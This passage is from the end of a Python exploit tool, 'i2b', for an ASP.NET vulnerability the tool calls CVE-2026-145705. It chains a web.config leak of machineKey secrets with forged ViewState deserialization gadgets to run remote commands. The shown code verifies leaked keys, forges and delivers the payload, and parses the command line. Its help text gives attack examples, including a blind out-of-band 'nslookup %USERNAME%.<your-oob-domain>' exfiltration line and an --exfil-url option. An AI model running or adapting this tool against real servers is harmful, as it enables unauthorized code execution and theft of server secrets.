    page_path = page.split("?", 1)[0]
    if not page_path.startswith("/"):
        page_path = "/" + page_path
    app_base = page_path.rsplit("/", 1)[0].rstrip("/")
    log(f"[*] chain: application base from --page: {app_base or '/'}")
    if not args.file:
        args.file = f"{app_base}/web.config"
        log(f"[*] chain: --file not set; defaulting leak target to {args.file}")
    args._app_base = app_base
    if not args.vehicle and app_base:
        log(f"[*] chain: --vehicle not set; trying well-known vehicles "
            f"under {app_base}/ first, then root")

    args.verify_page = page
    result, _code = run_leak(target, args)

    leaks = result.get("leaks") or {}
    candidates = leaks.get("validationKey") or []
    if args.validation_key:
        candidates = [args.validation_key] + candidates
    dcandidates = leaks.get("decryptionKey") or []
    if args.decryption_key:
        dcandidates = [args.decryption_key] + dcandidates
    if not candidates:
        if not args.vehicle:
            log(f"[i] tip: pin a cached static file (4-256 KB) of the same "
                f"application with --vehicle {app_base}/<file>.")
        log("[-] chain: leak produced no validationKey candidate; cannot exec.")
        return 1

    log(f"\n[*] chain: {len(candidates)} validationKey / {len(dcandidates)} "
        f"decryptionKey candidate(s); verifying against {page}")
    _url, _html, _hidden, viewstate, gen = _fetch_page_state(target, page, args)
    for vk in candidates:
        matches = detect_scheme(viewstate, bytes.fromhex(vk), gen, page)
        if not matches:
            log(f"    [i] {vk[:16]}… did not verify against {page}")
            continue
        scheme, params = matches[0]
        log(f"[+] chain: validationKey {vk[:16]}… VERIFIED ({_describe(scheme, params)})")
        dk = None
        if scheme == "framework45":
            dk = next((d for d in dcandidates if verify_decryption_key(
                viewstate, d, params, args.decryption_alg)), None)
            if not dk:
                log("[-] chain: Framework45 page but no leaked decryptionKey "
                    "decrypts its ViewState; cannot forge.")
                return 1
            log(f"[+] chain: decryptionKey {dk[:16]}… VERIFIED")
        code, exec_result = _forge_and_deliver(target, args, vk, page, dk)
        if args.json:
            result["chain_exec"] = exec_result
            result["chain_verified_key_prefix"] = vk[:16]
            with open(args.json, "w", encoding="utf-8") as output:
                json.dump(result, output, indent=2)
        return code
    log("[-] chain: no validationKey verifies against the page; not firing.")
    return 1


# ==========================================================================
# CLI
# ==========================================================================

def determine_mode(args):
    wants_exec = bool(args.command or args.blob)
    if wants_exec and args.validation_key:
        return "exec"
    if wants_exec:
        return "chain"
    if args.validation_key:
        return "check"
    return "leak"


def build_parser():
    parser = argparse.ArgumentParser(
        prog="i2b",
        description="Unified CVE-2026-145705 leak + ViewState RCE tool. "
                    "Modes: leak (default), check (--validation-key), "
                    "exec (--validation-key + -c), chain (-c).",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""examples:
  leak:   i2b.py https://host/app/ --file web.config --verify-page /app/default.aspx --insecure
  check:  i2b.py https://host/ --validation-key <HEX> [--decryption-key <HEX>] \\
            --page /app/default.aspx --insecure
  exec:   i2b.py https://host/ --validation-key <HEX> [--decryption-key <HEX>] \\
            --page /app/default.aspx -c 'whoami & hostname' --insecure
  chain:  i2b.py https://host/ --page /app/default.aspx -c 'whoami /user' --insecure
  blind:  i2b.py https://host/ --validation-key <HEX> --page /app/default.aspx \\
            --gadget tcd -c 'nslookup %USERNAME%.<your-oob-domain>' --insecure

exec/chain print the command's output (in-band XAML gadget, default). Exit
status: 0 success, 1 not achieved, 2 usage error.
""")
    parser.add_argument("target", help="target URL, e.g. https://host/app/")

    # ---- leak-leg options ----
    leak = parser.add_argument_group("leak options")
    leak.add_argument("--file", metavar="PATH[,PATH...]",
                      help="target file(s) to leak, comma-separated (default: web.config)")
    leak.add_argument("--vehicle", help="fix the vehicle path (well-known candidates otherwise)")
    leak.add_argument("--shortname", default=None,
                      help="8.3 short name of web.config (default: WEB~1.CON)")
    leak.add_argument("--expect", metavar="TEXT", help="marker expected only in an out-of-bounds tail")
    leak.add_argument("--verify-page", metavar="PATH",
                      help="ASP.NET page of the same application; a leaked/known "
                           "validationKey is checked against its signed __VIEWSTATE. "
                           "Also the delivery page for exec/chain (alias: --page).")
    leak.add_argument("--save-file", metavar="FILE", help="save each extracted region separately")
    leak.add_argument("--save-leak", metavar="FILE", help="save each validated tail separately")
    leak.add_argument("--json", metavar="FILE", help="save the result as JSON")
    leak.add_argument("--probe", action="store_true",
                      help="only check whether the target speaks HTTP/2")
    leak.add_argument("--verbose", action="store_true",
                      help="log every sweep request and Content-Range part")
    leak.add_argument("--crawl", type=int, default=10, metavar="N",
                      help="vehicle discovery: also read up to N same-origin pages "
                           "linked from the target/--verify-page, one level deep, "
                           "read-only (default: 10; 0 = seed pages only)")
    leak.add_argument("--no-cachebust", action="store_true",
                      help="do not add a unique query string to vehicle requests "
                           "(by default it bypasses the http.sys kernel cache so "
                           "every static file, incl. images, is a usable vehicle)")

    # ---- RCE-leg options ----
    rce = parser.add_argument_group("RCE options (exec / chain)")
    rce.add_argument("--validation-key", metavar="HEX",
                     help="known machineKey validationKey (hex). With -c: exec. "
                          "Alone: check (verify against page, read-only).")
    rce.add_argument("--decryption-key", metavar="HEX",
                     help="machineKey decryptionKey (hex). Required for "
                          "Framework45 pages (their ViewState is encrypted)")
    rce.add_argument("--decryption-alg", default="AES", choices=DECRYPTION_ALGS,
                     help="machineKey decryption algorithm (default: AES)")
    rce.add_argument("-c", "--command", metavar="CMD",
                     help="command for the gadget. With --validation-key: exec. "
                          "Alone: chain (leak then exec). 'cmd /c ' is prepended "
                          "unless --rawcmd.")
    rce.add_argument("--page", metavar="PATH",
                     help="WebForms page to verify/forge/deliver against "
                          "(alias for --verify-page; required for check/exec/chain)")
    rce.add_argument("--validation-alg", default="HMACSHA256",
                     choices=list(MAC_ALGS),
                     help="MAC algorithm when forcing a scheme without a live match "
                          "(default: HMACSHA256; auto-detection overrides)")
    rce.add_argument("--scheme", choices=["legacy", "framework45"],
                     help="force the signing scheme (default: auto-detect from the live page)")
    rce.add_argument("--generator", metavar="HEX",
                     help="__VIEWSTATEGENERATOR hex (legacy MAC modifier); "
                          "default: fetched from the live page")
    rce.add_argument("--rawcmd", action="store_true",
                     help="do not prepend 'cmd /c ' to the command")
    rce.add_argument("--blob", metavar="FILE",
                     help="pre-made BinaryFormatter blob (skips the built-in generator)")
    rce.add_argument("--harness", metavar="PATH",
                     help="use an external mono genblob.exe instead of the "
                          "built-in TypeConfuseDelegate generator")
    rce.add_argument("--gadget", choices=["auto", "xaml", "tcd"], default="auto",
                     help="auto (default): in-band XAML gadget, the command's "
                          "output comes back in the POST response; if no output "
                          "comes back (target lacks Microsoft.PowerShell.Editor/"
                          "WPF), fall back to tcd. xaml: in-band only. tcd: "
                          "blind TypeConfuseDelegate Process.Start (confirm via "
                          "--exfil-url or an out-of-band callback). --rawcmd, "
                          "--blob and --harness imply tcd")
    rce.add_argument("--wait", type=float, default=30.0, metavar="SECONDS",
                     help="in-band gadget: how long the request waits for the "
                          "command before returning its output so far "
                          "(default: 30)")
    rce.add_argument("--exfil-url", metavar="URL",
                     help="GET this URL after delivery to retrieve command output")
    rce.add_argument("--print-viewstate", action="store_true",
                     help="print the forged __VIEWSTATE instead of delivering")
    rce.add_argument("--force", action="store_true",
                     help="deliver even if the key does not verify against the page")

    # ---- shared ----
    shared = parser.add_argument_group("shared options")
    shared.add_argument("--insecure", action="store_true",
                        help="disable TLS certificate verification (self-signed lab certs)")
    shared.add_argument("--timeout", type=float, default=15.0,
                        help="per-request wall-clock timeout (default: 15 seconds)")
    shared.add_argument("--max-body", type=int, default=1024 * 1024,
                        help="maximum buffered response body (default: 1 MiB)")
    shared.add_argument("--inspect", metavar="VIEWSTATE_B64",
                        help="offline: decode + show the OSF structure of a real ViewState, then exit")
    return parser


def validate_args(parser, args):
    if args.timeout <= 0:
        parser.error("--timeout must be positive")
    if args.max_body < 576 * 1024:
        parser.error("--max-body must be at least 589824")
    if args.shortname and not re.fullmatch(
            r"[A-Za-z0-9_!#$%&(){}@^`~'-]{1,8}"
            r"(?:\.[A-Za-z0-9_!#$%&(){}@^`~'-]{1,3})?", args.shortname):
        parser.error("--shortname must be a single valid 8.3-style name")

    # --page is an alias for --verify-page
    if args.page and not args.verify_page:
        args.verify_page = args.page
    elif args.verify_page and not args.page:
        args.page = args.verify_page

    for opt in ("validation_key", "decryption_key", "generator"):
        value = getattr(args, opt)
        if value is not None:
            value = value.strip()
            if not re.fullmatch(r"(?:[0-9A-Fa-f]{2})+" if opt != "generator"
                                else r"[0-9A-Fa-f]{1,8}", value):
                parser.error(f"--{opt.replace('_', '-')} must be hex")
            setattr(args, opt, value)

    mode = determine_mode(args)
    if mode in ("check", "exec", "chain") and not args.page:
        parser.error(f"{mode} mode needs --page (the WebForms page path), "
                     f"e.g. --page /i2b/app.aspx")
    if mode in ("exec", "check") and not args.validation_key:
        parser.error(f"{mode} mode needs --validation-key")
    if args.blob and not os.path.isfile(args.blob):
        parser.error(f"--blob file not found: {args.blob}")
    if args.wait <= 0:
        parser.error("--wait must be positive")
    if args.gadget == "xaml":
        clash = [flag for flag, on in (("--rawcmd", args.rawcmd),
                                       ("--blob", args.blob),
                                       ("--harness", args.harness)) if on]
        if clash:
            parser.error(f"--gadget xaml cannot be combined with "
                         f"{', '.join(clash)} (they build a TypeConfuseDelegate "
                         f"blob)")
    if mode in ("leak", "chain") and not _HAVE_H2 and not args.probe:
        parser.error(f"{mode} mode needs the 'h2' package: "
                     f"pip install h2")
    return mode


def main():
    parser = build_parser()
    args = parser.parse_args()
    mode = validate_args(parser, args)

    # Offline utility: inspect a ViewState's OSF structure and exit.
    if args.inspect:
        raw = base64.b64decode(args.inspect)
        log(f"[*] decoded {len(raw)} bytes")
        log(f"[*] magic: {raw[0]:02X} {raw[1]:02X} (expect FF 01)")
        if len(raw) > 2:
            tok = raw[2]
            log(f"[*] token byte: 0x{tok:02X} ({tok}) "
                f"{'= Token_BinarySerialized' if tok == OSF_TOKEN_BINARY_SERIALIZED else ''}")
        return 0

    log(f"[*] mode: {mode}")
    try:
        if mode == "leak":
            _result, code = run_leak(args.target, args)
            return code
        if mode == "check":
            return run_check_mode(args.target, args)
        if mode == "exec":
            return run_exec_mode(args.target, args)
        if mode == "chain":
            return run_chain_mode(args.target, args)
    except KeyboardInterrupt:
        log("\n[!] interrupted")
        return 130


if __name__ == "__main__":
    sys.exit(main())